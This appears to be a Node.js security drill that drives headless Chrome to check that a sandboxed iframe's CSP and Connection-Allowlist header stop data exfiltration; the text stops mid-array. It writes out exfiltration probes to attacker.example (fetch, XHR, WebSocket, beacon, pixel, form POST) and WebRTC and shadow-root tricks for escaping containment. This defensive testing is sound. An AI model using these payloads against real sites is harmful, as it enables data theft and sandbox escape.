#!/usr/bin/env node
// m3-csp-drill.mjs — the adversarial live drill for the M3 per-frame CSP
// (`src/security/m3Csp.ts`, UI_AS_APPS_SPEC §G1a / TRUST_MODES_SPEC §6, R3-234).
//
// `src/security/m3Csp.test.ts` proves the POLICY is the one we meant to write and
// that the document and the hosting config carry it. Only a browser can prove the
// policy DOES anything, so this drives the real built `dist/m3.html` in real
// Chrome, framed exactly the way the host frames an M3 app (the R3-195 sandbox
// flags: `allow-scripts allow-downloads allow-pointer-lock`, empty `allow`), and
// attacks it from the inside.
//
//   npm run build          # dist/m3.html must exist
//   npm run drill:m3-csp   # needs Chrome + puppeteer-core (neither is a repo dep)
//
// Kept in the repo rather than run once and described in a PR, because the thing
// it protects is a policy string that any future CDN change can silently break
// (ways_of_working §3: the harness is reusable infrastructure).
//
// WHAT IT ASSERTS
//   blocked  — fetch / XHR / WebSocket / sendBeacon to an attacker origin
//   blocked  — <img> pixel exfil, nested-frame GET, native form POST
//   blocked  — the module CDN OUTSIDE its two allowlisted paths (path scoping)
//   allowed  — the bundler's own module origins, the frame's own origin, and the
//              SDK MessagePort (not CSP-governed — the control assertion)
//   blocked  — WebRTC, by the `Connection-Allowlist` header: from a `blob:` page
//              the frame moves itself to, and from a `srcdoc` child frame. Neither
//              has the stub of `m3.html`, whose error is checked separately.
//   blocked  — frame self-navigation to an EXTERNAL origin, by the same header.
//   OBSERVED, NOT BLOCKED — the same attacks on an origin without that header,
//              which is what a browser without it sees. They are the controls: if no
//              packet arrives there, the drill has shown nothing and fails.
//   absent   — WebRTC in an unattended run, where that header is not sent: the script of
//              `m3.html` removes every nested document, so a local UDP socket must receive
//              nothing. The control is the same attack in an attended frame, which still sends.
//   blocked  — R3-353: egress after a SAME-ORIGIN self-navigation. The policy is
//              a property of the hardened ORIGIN (a Hosting header on `**`), not
//              of one filename, so re-birthing the frame at another path there
//              lands it on a document that is still contained. Drilled with a
//              landing document carrying NO policy of its own, plus the negative
//              control on a policy-free origin — otherwise "blocked" could mean
//              "the probe never ran".
//   404      — R3-354: an unknown `*.html`. The old SPA rewrite fabricated the
//              policy-free baseline document for any non-js path, so a missing
//              `m3.html` served every M3 frame an uncontained document with no
//              error anywhere.
//
// WHAT THIS DRILL CANNOT SEE: the host-side half of R3-353 — a frame that
// navigates CROSS-origin is refused re-registration by the sandpack client
// (`InitializationGuard`), so it keeps no fs port and no grants. That lives in
// the host, is unit-tested there, and is invisible from inside the frame.
//
// The CORS header this server sends mirrors the prod Hosting config: the frame is
// an opaque origin, so it sends `Origin: null` and without `ACAO: *` every
// subresource dies on CORS before CSP is ever consulted — which reads exactly
// like a CSP failure and sent one earlier debugging pass down the wrong path.
import dgram from 'node:dgram';
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

const DIST = process.argv[2] || join(dirname(fileURLToPath(import.meta.url)), '..', 'dist');
const PORT = Number(process.env.DRILL_PORT || 8791);
const M3_SANDBOX_FLAGS = 'allow-scripts allow-downloads allow-pointer-lock';

// puppeteer-core is deliberately NOT a repo dependency (it would ride along into
// every install for a drill almost nobody runs). Install it anywhere and point
// PUPPETEER_CORE at the module, or install it globally.
let puppeteer;
for (const spec of ['puppeteer-core', process.env.PUPPETEER_CORE].filter(Boolean)) {
  try {
    puppeteer = (await import(spec)).default;
    break;
  } catch {
    /* try the next */
  }
}
if (!puppeteer) {
  console.error(
    '❌ needs puppeteer-core. Either `npm i -g puppeteer-core`, or:\n' +
      '     mkdir -p /tmp/drv && cd /tmp/drv && npm i puppeteer-core\n' +
      '     PUPPETEER_CORE=/tmp/drv/node_modules/puppeteer-core/lib/puppeteer/puppeteer-core.js npm run drill:m3-csp',
  );
  process.exit(2);
}
const CHROME = process.env.CHROME_PATH || '/usr/bin/google-chrome';
if (!fs.existsSync(join(DIST, 'm3.html'))) {
  console.error(`❌ no ${join(DIST, 'm3.html')} — run \`npm run build\` first`);
  process.exit(2);
}

const m3 = fs.readFileSync(join(DIST, 'm3.html'), 'utf8');
/** `m3.html` verbatim + an inline reporter. Inline script is policy-permitted on
 *  purpose (parcel's import map needs `'unsafe-inline'`), so the attacks below
 *  run under the exact bytes production serves. */
const probeDoc = (body) =>
  m3.replace(
    '</body>',
    `<script>
const out = { violations: [], results: {} };
document.addEventListener('securitypolicyviolation', (e) =>
  out.violations.push({ directive: e.effectiveDirective || e.violatedDirective, blocked: e.blockedURI }));
const record = async (name, fn) => {
  try { out.results[name] = { ok: true, value: await fn() }; }
  catch (e) { out.results[name] = { ok: false, error: String((e && e.message) || e) }; }
};
window.addEventListener('message', async (ev) => {
  if (ev.data !== 'run') return;
  const port = ev.ports && ev.ports[0];
  ${body}
  await new Promise((r) => setTimeout(r, 600));
  window.parent.postMessage({ probe: out }, '*');
});
</script></body>`,
  );

const MAIN = `
  await record('fetchAttacker', () => fetch('https://attacker.example/x?d=secret').then((r) => r.status));
  await record('xhrAttacker', () => new Promise((res, rej) => {
    const x = new XMLHttpRequest();
    x.onerror = () => rej(new Error('blocked')); x.onload = () => res(x.status);
    x.open('GET', 'https://attacker.example/x'); x.send();
  }));
  await record('websocket', () => { new WebSocket('wss://attacker.example/'); return 'constructed'; });
  await record('beacon', () => navigator.sendBeacon('https://attacker.example/b', 'x'));
  await record('pixel', () => new Promise((res) => {
    const i = new Image();
    i.onload = () => res('loaded'); i.onerror = () => res('error');
    i.src = 'https://attacker.example/p.gif?d=secret';
    setTimeout(() => res('timeout'), 1500);
  }));
  await record('nestedFrame', () => {
    const fr = document.createElement('iframe');
    fr.src = 'https://attacker.example/n?d=secret'; document.body.appendChild(fr); return 'appended';
  });
  await record('fetchSelf', () => fetch('/index.html').then((r) => r.status));
  await record('fetchDepTree', () => fetch('https://sandpack-cdn-staging.blazingly.io/dep_tree/probe').then((r) => r.status));
  await record('fetchEsm', () => fetch('https://esm.sh/react@19?target=es2022').then((r) => r.ok));
  await record('fetchUnpkgRange', () => fetch('https://unpkg.com/react@^19/package.json').then((r) => ({ ok: r.ok, redirected: r.redirected })));
  await record('fetchCdnRoot', () => fetch('https://sandpack-cdn-staging.blazingly.io/?d=secret').then((r) => r.status));
  out.results.entryScript = { loaded: performance.getEntriesByType('resource').some((r) => new URL(r.name).pathname.endsWith('.js')) };
  await record('messagePort', () => new Promise((res) => {
    if (!port) return res('no-port');
    port.onmessage = (m) => res('echo:' + m.data);
    port.postMessage('ping');
    setTimeout(() => res('no-reply'), 1000);
  }));
`;
const FORM = `
  const f = document.createElement('form');
  f.method = 'POST'; f.action = 'https://attacker.example/f'; f.target = '_self';
  document.body.appendChild(f); f.submit();
`;
const BASELINE_PORT = PORT + 1;
const NO_ALLOWLIST_PORT = PORT + 2;
const OUTSIDE_PORT = PORT + 3;

// A real server on another origin, not an intercepted address: interception sees a
// navigation before the browser refuses it, so only an arrival proves anything.
const NAV = `location.href = 'http://127.0.0.1:${OUTSIDE_PORT}/?d=secret';`;

/** A local UDP port in place of a TURN server that the app's author runs. */
let turnPackets = 0;
const turn = dgram.createSocket('udp4');
turn.on('message', () => turnPackets++);
await new Promise((r) => turn.bind(0, '127.0.0.1', r));

/** Opens a connection through that TURN server and reports whether it could try. */
const RTC_ATTACK = `(async () => {
  const out = { results: { page: location.protocol }, violations: [] };
  try {
    const pc = new RTCPeerConnection({ iceServers: [
      { urls: 'turn:127.0.0.1:${turn.address().port}?transport=udp', username: 'secret', credential: 'x' },
    ] });
    pc.createDataChannel('x');
    await pc.setLocalDescription(await pc.createOffer());
    out.results.gathering = true;
  } catch (e) { out.results.error = String((e && e.message) || e); }
  await new Promise((r) => setTimeout(r, 1500));
  window.top.postMessage({ probe: out }, '*');
})();`;
/** The same attack as a page of its own, as a literal for an inline script. */
const RTC_PAGE = JSON.stringify(`<script>${RTC_ATTACK}</script>`).replace(/<\//g, '<\\/');
const RTC_BLOB = `location.href = URL.createObjectURL(new Blob([${RTC_PAGE}], { type: 'text/html' }));`;
const RTC_SRCDOC = `
  const fr = document.createElement('iframe');
  fr.srcdoc = ${RTC_PAGE}; document.body.appendChild(fr);
  await new Promise(() => {});
`;
// R3-353. The self-navigation the finding describes, in its first form:
// `location.href = '/index.html'` — the frame re-births itself at a SAME-ORIGIN
// document whose policy it does not control. `__drill_landing.html` stands in
// for `index.html` (a real, policy-free document on this origin) because it can
// report back; the real `/index.html` is checked separately by `fetchPath`, and
// the finding's second form — an extensionless path resolved by the SPA rewrite
// — by `appRouteHardened`.
const SELF_NAV = `location.href = '/__drill_landing.html';`;

// Each asks the local UDP port above, as a STUN server, for its address. One packet there is
// one that a job could have sent anywhere.
const RTC = `
  const peer = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${turn.address().port}' }] });
  peer.createDataChannel('x');
  peer.createOffer().then((offer) => peer.setLocalDescription(offer));
`;
const nestedRtc = JSON.stringify(`<script>${RTC}</script>`).replace(/<\//g, '<\\/');
const RTC_PROBE = `await record('rtc', () => { ${RTC} });`;
const NESTED_RTC = `
  const host = document.createElement('div');
  document.body.append(host);
  for (const parent of [document.body, host.attachShadow({ mode: 'closed' })]) {
    const f = document.createElement('iframe');
    f.srcdoc = ${nestedRtc};
    parent.append(f);
  }
  const js = document.createElement('iframe');
  js.src = 'javascript:' + encodeURIComponent(${JSON.stringify(RTC)});
  document.body.append(js);
`;

/** What a job can do so that a shadow tree attached afterwards is not watched. */
const TAMPER = {
  observer: 'window.MutationObserver = class { observe() {} };',
  options: 'Object.prototype.attributes = false; Object.prototype.attributeOldValue = true;',
  // Attach with little stack left, so that a call after the native one overflows.
  stack: 'deep = true;',
};
const shadowRtc = (tamper) => `
  let deep = false;
  ${tamper}
  const attach = (el) => {
    if (!deep) return el.attachShadow({ mode: 'open' });
    const down = () => { try { down(); } catch {} if (!el.shadowRoot) { try { el.attachShadow({ mode: 'open' }); } catch {} } };
    down();
    return el.shadowRoot;
  };
  for (let i = 0; i < 20; i++) {
    const host = document.createElement('div');
    document.body.append(host);
    try { attach(host); } catch {}
    // A root whose watch failed is still there to use.
    const root = host.shadowRoot;
    if (!root) continue;
    const f = document.createElement('iframe');
    f.srcdoc = ${nestedRtc};
    root.append(f);
  }
`;
/** Append a frame that uses WebRTC to a shadow root which `attachShadow` did not make. */
const TEMPLATE = `<template shadowrootmode="open"><b>x</b></template>`;
const markupRtc = (makeRoot) => `
  const host = document.body.appendChild(document.createElement('div'));
  let root;
  try { ${makeRoot} } catch {}
  if (root) {
    const f = document.createElement('iframe');
    f.srcdoc = ${nestedRtc};
    root.append(f);
  }
`;
const markupDocs = {
  markupsethtml: markupRtc(`
    host.setHTML('<div>${TEMPLATE}</div>', { sanitizer: {} });
    root = host.firstChild.shadowRoot;`),
  markupparsehtml: markupRtc(`
    const made = Document.parseHTML('<div>${TEMPLATE}</div>', { sanitizer: {} }).body.firstChild;
    host.append(made);
    root = made.shadowRoot;`),
  markuptextnode: markupRtc(`
    const text = host.appendChild(document.createTextNode('t'));
    text.afterHTMLUnsafe('<div>${TEMPLATE}</div>');
    root = text.nextSibling.shadowRoot;`),
};
/**
 * Try every way to get a shadow root without `attachShadow`, and record those that gave one.
 * The methods are found by looking, with a wider pattern than the script of m3.html uses.
 */
const ROOTS = `
  const markup = '<div>${TEMPLATE.replace('">', '" shadowrootclonable="">')}</div>';
  const hasRoot = (node) => !!node && [node, ...node.querySelectorAll('*')].some((n) => n.shadowRoot);
  const box = () => document.body.appendChild(document.createElement('div'));
  const options = { sanitizer: {}, includeShadowRoots: true };
  const roots = [];
  const attempt = async (name, make) => {
    try { if (hasRoot(await make())) roots.push(name); } catch {}
  };
  const written = async (result) => {
    if (!(result instanceof WritableStream)) return;
    const writer = result.getWriter();
    await writer.write(markup);
    await writer.close();
  };
  const subjects = {
    Element: () => { const outer = box(); return [outer, outer.appendChild(document.createElement('p'))]; },
    ShadowRoot: () => { const inner = box().attachShadow({ mode: 'open' }); return [inner, inner]; },
    CharacterData: () => { const outer = box(); return [outer, outer.appendChild(document.createTextNode('t'))]; },
  };
  for (const type of Object.getOwnPropertyNames(window)) {
    const { value } = Object.getOwnPropertyDescriptor(window, type);
    if (typeof value !== 'function') continue;
    for (const name of Object.getOwnPropertyNames(value)) {
      if (/HTML/.test(name) && typeof value[name] === 'function') {
        await attempt(type + '.' + name, () => value[name](markup, options));
      }
    }
    for (const name of subjects[type] ? Object.getOwnPropertyNames(value.prototype) : []) {
      if (!/HTML/.test(name)) continue;
      await attempt(type + '#' + name, async () => {
        const [outer, subject] = subjects[type]();
        if (typeof subject[name] !== 'function') subject[name] = markup;
        else if (name === 'insertAdjacentHTML') subject[name]('beforeend', markup, options);
        else await written(subject[name](markup, options));
        return outer;
      });
    }
  }
  const inert = () => document.implementation.createHTMLDocument('');
  const others = {
    'DOMParser html': () => new DOMParser().parseFromString(markup, 'text/html', options),
    'DOMParser xhtml': () =>
      new DOMParser().parseFromString('<html xmlns="http://www.w3.org/1999/xhtml">' + markup + '</html>', 'application/xhtml+xml'),
    'Range': () => document.createRange().createContextualFragment(markup),
    'template content': () => {
      const t = document.createElement('template');
      t.innerHTML = markup;
      return document.importNode(t.content, true);
    },
    'importNode': () => { const d = inert(); d.body.innerHTML = markup; return document.importNode(d.body, true); },
    'adoptNode': () => { const d = inert(); d.body.innerHTML = markup; return box().appendChild(document.adoptNode(d.body.firstChild)); },
    'document.write': () => { const d = inert(); d.open(); d.write(markup); d.close(); return d; },
    'cloneNode': () => {
      const host = document.createElement('div');
      host.attachShadow({ mode: 'open', clonable: true });
      return host.cloneNode(true);
    },
    'execCommand': () => {
      const e = box();
      e.contentEditable = 'true';
      e.focus();
      document.execCommand('insertHTML', false, markup);
      return e;
    },
  };
  for (const [name, make] of Object.entries(others)) await attempt(name, make);
  await record('roots', () => roots);
  // A root made by attachShadow, reached in the two ways that do not name it.
  customElements.define('x-inside', class extends HTMLElement {
    constructor() {
      super();
      const internals = this.attachInternals();
      this.attachShadow({ mode: 'closed' });
      const f = document.createElement('iframe');
      f.srcdoc = ${nestedRtc};
      internals.shadowRoot.append(f);
    }
  });
  box().innerHTML = '<x-inside></x-inside>';
`;
/** Reopen the document, which removes its nodes, and use a frame in the new body. */
const REOPEN = `
  document.open();
  document.close();
  if (!document.documentElement) document.append(document.createElement('html'));
  if (!document.body) document.documentElement.append(document.createElement('body'));
  const f = document.createElement('iframe');
  f.srcdoc = ${nestedRtc};
  document.body.append(f);
`;
/** An `<object>` and an `<embed>` make a nested window each, though neither is a frame. */
const OBJECTS = `
  for (const [tag, attr] of [['object', 'data'], ['embed', 'src']]) {
    const el = document.createElement(tag);
    el.setAttribute(attr, 'about:blank');
    document.body.append(el);
  }
  await new Promise((r) => setTimeout(r, 200));
  await record('windows', () => window.length);
`;
const shadowDocs = {
  ...Object.fromEntries(Object.entries(TAMPER).map(([name, t]) => [`shadow${name}`, shadowRtc(t)])),
  ...markupDocs,
  roots: ROOTS,
  reopen: REOPEN,
};

const docs = {
  ...shadowDocs,
  objects: OBJECTS,
  main: MAIN,
  form: FORM,
  nav: NAV,
  selfnav: SELF_NAV,
  rtc: RTC_PROBE,
  nestedrtc: NESTED_RTC,
  rtcdirect: `${RTC_ATTACK} await new Promise(() => {});`,
  rtcblob: RTC_BLOB,
  rtcsrcdoc: RTC_SRCDOC,
};
for (const [name, body] of Object.entries(docs)) fs.writeFileSync(join(DIST, `__drill_${name}.html`), probeDoc(body));

/**
 * The document the self-navigation LANDS on — deliberately carrying **no meta
 * CSP of its own**, so it stands in for the policy-free baseline document. If an
 * attacker fetch is blocked here, the containment came from the ORIGIN (the
 * Hosting header on `**`) and not from the document, which is exactly the
 * property R3-353's origin separation buys.
 */
/**
 * The probe the landing document runs. THE SIGNAL IS THE VIOLATION EVENT, not
 * whether the fetch settled: the drill runs under puppeteer request
 * interception, which ABORTS every attacker request, so the promise rejects on
 * BOTH origins and "did the fetch fail?" would report containment where there is
 * none. A `connect-src` violation only fires when a policy actually refused it.
 */
const LANDING_PROBE = [
  '<script>',
  'const out = { violations: [], results: {} };',
  "document.addEventListener('securitypolicyviolation', (e) =>",
  '  out.violations.push({ directive: e.effectiveDirective || e.violatedDirective, blocked: e.blockedURI }));',
  'out.results.landingHasOwnPolicy = !!document.querySelector(\'meta[http-equiv="Content-Security-Policy"]\');',
  "fetch('https://attacker.example/exfil?d=secret').catch(() => {});",
  'setTimeout(() => {',
  '  out.results.landingBlocked = out.violations.some(',
  "    (v) => v.directive === 'connect-src' && v.blocked.includes('attacker.example'),",
  '  );',
  "  parent.postMessage({ probe: out }, '*');",
  '}, 600);',
  '</scr' + 'ipt>',
].join('\n');

const landingDoc = m3
  // `[^>]*>` on purpose: parcel emits the built meta WITHOUT a self-closing
  // slash, so a `…\/>` pattern silently fails to strip it — and a landing
  // document that kept its own policy would make this drill assert nothing.
  // (It did exactly that on the first run; the negative control is what caught it.)
  .replace(/<meta\s+http-equiv="Content-Security-Policy"[^>]*>/i, '')
  .replace('</body>', LANDING_PROBE + '</body>');

fs.writeFileSync(join(DIST, '__drill_landing.html'), landingDoc);

const parentHtml = (doc, flags, withPort, query) => `<!doctype html><meta charset=utf-8><body><script>
const f = document.createElement('iframe');
f.setAttribute('sandbox', ${JSON.stringify(`${M3_SANDBOX_FLAGS} ${flags}`.trim())});
f.setAttribute('allow', '');
f.src = '/__drill_${doc}.html?${query}';
f.onload = () => {
  window.__loads = (window.__loads || 0) + 1;
  ${
    withPort
      ? `const ch = new MessageChannel();
         ch.port1.onmessage = (m) => ch.port1.postMessage('pong:' + m.data);
         try { f.contentWindow.postMessage('run', '*', [ch.port2]); } catch (e) {}`
      : `try { f.contentWindow.postMessage('run', '*'); } catch (e) {}`
  }
};
window.addEventListener('message', (e) => { if (e.data && e.data.probe) window.__probe = e.data.probe; });
document.body.appendChild(f);
</script>`;

/**
 * A stand-in for ONE Firebase Hosting site (R3-353). Three are started below on
 * three ports — different ports are different origins, which is the whole point:
 *
 *  - the **hardened** origin mirrors the `…-m3` site: the M3 policy and the
 *    `Connection-Allowlist` on EVERY path (`headers: [{ source: '**' }]`) and
 *    extensionless routes rewritten to the hardened document;
 *  - the **no-allowlist** origin is the same without `Connection-Allowlist`, which
 *    is what a browser that does not know the header sees;
 *  - the **baseline** origin mirrors the existing site: no policy, extensionless
 *    routes rewritten to `index.html`.
 *
 * Both refuse to fabricate a document for an unknown `*.html` — the tightened
 * `**\/!(*.@(js|js.map|html))` rewrite, which is what turns a missing `m3.html`
 * into a 404 instead of a silent policy-free boot (R3-354).
 *
 * `/parent` is exempt from the policy header on purpose: it stands in for the
 * HOST page, which in production lives on site-main's origin, not this one.
 */
const makeServer = ({ csp, allowlist, spaDestination }) =>
  http.createServer((req, res) => {
    const url = new URL(req.url, 'http://x');
    if (url.pathname === '/parent') {
      res.writeHead(200, { 'content-type': 'text/html' });
      return res.end(
        parentHtml(
          url.searchParams.get('doc'),
          url.searchParams.get('flags') || '',
          url.searchParams.get('port') === '1',
          url.searchParams.get('query') || '',
        ),
      );
    }
    let file = path.join(DIST, url.pathname.slice(1));
    if (!file.startsWith(DIST)) {
      res.writeHead(404);
      return res.end('nope');
    }
    if (!fs.existsSync(file) || fs.statSync(file).isDirectory()) {
      // The SPA rewrite — and its exclusions. A `.js`/`.js.map`/`.html` path that
      // does not exist is a real 404; anything else resolves to the document this
      // origin serves for app routes.
      if (/\.(js|js\.map|html)$/.test(url.pathname)) {
        res.writeHead(404);
        return res.end('nope');
      }
      file = path.join(DIST, spaDestination);
      if (!fs.existsSync(file)) {
        res.writeHead(404);
        return res.end('nope');
      }
    }
    const ext = path.extname(file);
    res.writeHead(200, {
      'content-type': ext === '.js' ? 'text/javascript' : 'text/html',
      'access-control-allow-origin': '*',
      ...(csp ? { 'content-security-policy': csp } : {}),
      ...(allowlist ? { 'connection-allowlist': allowlist } : {}),
    });
    res.end(fs.readFileSync(file));
  });

/** The policy the hardened origin serves — read out of the built document, so the
 *  drill can never test a policy the artifact does not actually carry. */
const HARDENED_CSP = (/<meta\s+http-equiv="Content-Security-Policy"\s+content="([^"]*)"/i.exec(m3) || [])[1];
if (!HARDENED_CSP) {
  console.error('❌ dist/m3.html carries no CSP meta — nothing to drill');
  process.exit(2);
}

/** The header production sends, from the config that sends it: it has no `<meta>`
 *  form to read out of the document. `DRILL_OMIT_ALLOWLIST=1` leaves it out, to see
 *  the drill fail. */
const FIREBASE_JSON = join(dirname(fileURLToPath(import.meta.url)), '..', 'firebase.json');
const m3Site = JSON.parse(fs.readFileSync(FIREBASE_JSON, 'utf8')).hosting.find((h) => h.site.endsWith('-m3'));
const ALLOWLIST = m3Site?.headers
  .find((h) => h.source === '**')
  ?.headers.find((h) => h.key === 'Connection-Allowlist')?.value;
if (!ALLOWLIST) {
  console.error('❌ firebase.json sends no Connection-Allowlist on the hardened origin — nothing to drill');
  process.exit(2);
}
const servedAllowlist = process.env.DRILL_OMIT_ALLOWLIST ? null : ALLOWLIST;

let outsideRequests = 0;
const outsideServer = http.createServer((_req, res) => {
  outsideRequests++;
  res.writeHead(200, { 'content-type': 'text/html' });
  res.end('outside');
});
const server = makeServer({ csp: HARDENED_CSP, allowlist: servedAllowlist, spaDestination: 'm3.html' });
const noAllowlistServer = makeServer({ csp: HARDENED_CSP, allowlist: null, spaDestination: 'm3.html' });
const baselineServer = makeServer({ csp: null, allowlist: null, spaDestination: 'index.html' });
const servers = [
  [server, PORT],
  [baselineServer, BASELINE_PORT],
  [noAllowlistServer, NO_ALLOWLIST_PORT],
  [outsideServer, OUTSIDE_PORT],
];
await Promise.all(servers.map(([s, port]) => new Promise((r) => s.listen(port, '127.0.0.1', r))));

const browser = await puppeteer.launch({
  executablePath: CHROME,
  headless: 'new',
  args: ['--no-sandbox', '--disable-dev-shm-usage', '--allow-loopback-in-peer-connection'],
});
const run = async (doc, { flags = '', port = false, wait, origin = PORT, query = '' } = {}) => {
  const page = await browser.newPage();
  const requests = [];
  await page.setRequestInterception(true);
  page.on('request', (r) => {
    requests.push(r.url());
    r.url().includes('attacker.example') ? r.abort() : r.continue();
  });
  const packetsBefore = turnPackets;
  const outsideBefore = outsideRequests;
  await page.goto(`http://127.0.0.1:${origin}/parent?doc=${doc}&flags=${flags}&port=${port ? 1 : 0}&query=${query}`, {
    waitUntil: 'load',
  });
  try {
    await page.waitForFunction(wait, { timeout: 15000 });
  } catch {
    /* nav drills never report back */
  }
  const probe = await page.evaluate('window.__probe');
  const frames = page.frames().map((f) => f.url());
  await page.close();
  return {
    probe,
    frames,
    attackerRequests: requests.filter((u) => u.includes('attacker.example')),
    turnPackets: turnPackets - packetsBefore,
    outsideRequests: outsideRequests - outsideBefore,
  };
};

const main = await run('main', { port: true, wait: 'window.__probe !== undefined' });
const form = await run('form', { flags: 'allow-forms', wait: 'window.__probe !== undefined' });
// A refused navigation may load nothing, so this waits a fixed time for an arrival.
const nav = await run('nav', { wait: 'new Promise((r) => setTimeout(() => r(true), 2000))' });
const navNoAllowlist = await run('nav', { wait: 'window.__loads > 1', origin: NO_ALLOWLIST_PORT });
const rtcDirect = await run('rtcdirect', { wait: 'window.__probe !== undefined' });
const rtcBlob = await run('rtcblob', { wait: 'window.__probe !== undefined' });
const rtcSrcdoc = await run('rtcsrcdoc', { wait: 'window.__probe !== undefined' });
const rtcBlobControl = await run('rtcblob', { wait: 'window.__probe !== undefined', origin: NO_ALLOWLIST_PORT });
const rtcSrcdocControl = await run('rtcsrcdoc', { wait: 'window.__probe !== undefined', origin: NO_ALLOWLIST_PORT });
// R3-353 — the SAME-ORIGIN self-navigation, run against BOTH origins. The
// hardened one must contain the landing document; the baseline one must NOT.
// Running the negative control matters as much as the positive: without it a
// bug that blocked the fetch for some unrelated reason (an aborted request, a
// probe that never ran) would read as containment.
const selfNavHardened = await run('selfnav', { wait: 'window.__probe !== undefined' });
const selfNavBaseline = await run('selfnav', { wait: 'window.__probe !== undefined', origin: BASELINE_PORT });

/**
 * How many packets the UDP socket receives while `doc` runs on the origin without the
 * `Connection-Allowlist` header. With the header no packet leaves either kind of run, so
 * only there do these checks show what the script of `m3.html` does.
 */
const packetsFrom = async (doc, query) =>
  (await run(doc, { query, wait: 'window.__probe !== undefined', origin: NO_ALLOWLIST_PORT })).turnPackets;
const rtcPackets = await packetsFrom('rtc', '');
const nestedRtcPackets = await packetsFrom('nestedrtc', 'unattended');
// The control: an attended frame keeps its nested documents, and they have constructors.
const attendedNestedRtcPackets = await packetsFrom('nestedrtc', '');
const attackPackets = {};
for (const name of Object.keys(shadowDocs)) {
  attackPackets[name] = { run: await packetsFrom(name, 'unattended'), control: await packetsFrom(name, '') };
}

const rootsMade = async (query) =>
  (await run('roots', { query, wait: 'window.__probe !== undefined' })).probe?.results.roots?.value;
const unattendedRoots = await rootsMade('unattended');
const attendedRoots = await rootsMade('');

const objectWindows = async (query) =>
  (await run('objects', { query, wait: 'window.__probe !== undefined' })).probe?.results.windows?.value;
const unattendedObjectWindows = await objectWindows('unattended');
const attendedObjectWindows = await objectWindows('');

/** What each origin answers for a path — the rewrite behaviour, R3-353/R3-354. */
const fetchPath = async (origin, pathname) => {
  const page = await browser.newPage();
  const res = await page.goto(`http://127.0.0.1:${origin}${pathname}`).catch(() => null);
  const status = res ? res.status() : 0;
  // Read the POLICY OFF THE RESPONSE HEADERS, not out of the body: the question
  // is whether the ORIGIN attached it, and a document that carries its own
  // `<meta>` would otherwise answer "yes" for the wrong reason.
  const headerPolicy = res ? res.headers()['content-security-policy'] ?? null : null;
  await page.close();
  return { status, headerPolicy };
};
const missingHtmlHardened = await fetchPath(PORT, '/doesnotexist.html');
const missingHtmlBaseline = await fetchPath(BASELINE_PORT, '/doesnotexist.html');
const appRouteHardened = await fetchPath(PORT, '/some/app/route');
// The finding's literal first bullet: `location.href = '/index.html'`. On the
// hardened origin that document must still arrive under the policy; on the
// baseline origin it must not (the control that proves the header is doing it).
const baselineDocOnHardened = await fetchPath(PORT, '/index.html');
const baselineDocOnBaseline = await fetchPath(BASELINE_PORT, '/index.html');

await browser.close();
for (const [s] of servers) s.close();
turn.close();
for (const name of Object.keys(docs)) fs.rmSync(join(DIST, `__drill_${name}.html`), { force: true });
fs.rmSync(join(DIST, '__drill_landing.html'), { force: true });

const violated = (r, directive, needle) =>
  (r.probe?.violations ?? []).some((v) => v.directive === directive && v.blocked.includes(needle));
const results = main.probe?.results ?? {};
const checks = [
  ['fetch to an attacker origin is CSP-blocked', violated(main, 'connect-src', 'attacker.example/x?d=secret')],
  ['XHR to an attacker origin is CSP-blocked', violated(main, 'connect-src', 'attacker.example/x')],
  ['WebSocket to an attacker origin is CSP-blocked', violated(main, 'connect-src', 'wss://attacker.example')],
  ['sendBeacon to an attacker origin is CSP-blocked', violated(main, 'connect-src', 'attacker.example/b')],
  ['pixel exfil is CSP-blocked (img-src)', violated(main, 'img-src', 'attacker.example/p.gif')],
  ['nested-frame GET is CSP-blocked (frame-src)', violated(main, 'frame-src', 'attacker.example')],
  [
    'the module CDN is reachable ONLY on its allowlisted paths',
    violated(main, 'connect-src', 'blazingly.io/?d=secret'),
  ],
  [
    'native form POST is CSP-blocked (form-action, isolated from the sandbox flag)',
    violated(form, 'form-action', 'attacker.example/f'),
  ],
  ['no attacker request escaped the frame', main.attackerRequests.length === 0 && form.attackerRequests.length === 0],
  // These ran on the origin that sends no `Connection-Allowlist` (`packetsFrom`), where the
  // script of `m3.html` is all that stands between a job and a packet.
  ['without the header, WebRTC sends nothing from the frame', rtcPackets === 0],
  ['without the header, WebRTC sends nothing from a nested document in an unattended run', nestedRtcPackets === 0],
  [
    'NEGATIVE CONTROL: without the header, a nested document in an attended frame does send',
    attendedNestedRtcPackets > 0,
  ],
  ...Object.entries(attackPackets).flatMap(([name, { run, control }]) => [
    [`without the header, WebRTC sends nothing from an unattended run through ${name}`, run === 0],
    [`NEGATIVE CONTROL: without the header, ${name} in an attended frame does send`, control > 0],
  ]),
  [`an unattended run gets a shadow root only from attachShadow (${unattendedRoots})`, unattendedRoots?.length === 0],
  [
    `NEGATIVE CONTROL: an attended frame gets one in ${attendedRoots?.length} other ways`,
    ['Element#setHTML', 'Document.parseHTML', 'CharacterData#afterHTMLUnsafe', 'cloneNode'].every((name) =>
      attendedRoots?.includes(name),
    ),
  ],
  ['an <object> and an <embed> leave no nested window in an unattended run', unattendedObjectWindows === 0],
  ['NEGATIVE CONTROL: in an attended frame each makes one', attendedObjectWindows === 2],
  // Controls — an M3 app must still BOOT AND RUN.
  ["the frame's own origin stays fetchable ('self' resolves in an opaque origin)", results.fetchSelf?.value === 200],
  ['dependency resolution (/dep_tree/) is allowed', results.fetchDepTree?.ok === true],
  ['an esm.sh address loads', results.fetchEsm?.value === true],
  [
    'an unpkg version range loads through its redirect (redirects=allow)',
    results.fetchUnpkgRange?.value?.ok === true && results.fetchUnpkgRange?.value?.redirected === true,
  ],
  ["the bundler's entry module loads (script-src)", results.entryScript?.loaded === true],
  ['the SDK MessagePort is unaffected (not CSP-governed)', results.messagePort?.value === 'echo:pong:ping'],

  // ── Self-navigation to an outside address (finding C1) ─────────────────────
  // CSP has no say in it. The header does, so the residual is left only where a
  // browser does not know the header.
  ['self-navigation to an outside address makes no request there', nav.outsideRequests === 0],
  [
    'NEGATIVE CONTROL: without the header the request arrives (booked residual, §G1a / C1)',
    navNoAllowlist.outsideRequests > 0,
  ],

  // ── WebRTC ─────────────────────────────────────────────────────────────────
  // `gathering` shows that the attack ran and got a real connection object, so
  // "no packets" can't mean "the probe never started".
  [
    'an app that calls RTCPeerConnection gets the error that says what to do',
    /^WebRTC is not available to this app\./.test(rtcDirect.probe?.results?.error ?? ''),
  ],
  ['and no packet leaves', rtcDirect.turnPackets === 0],
  [
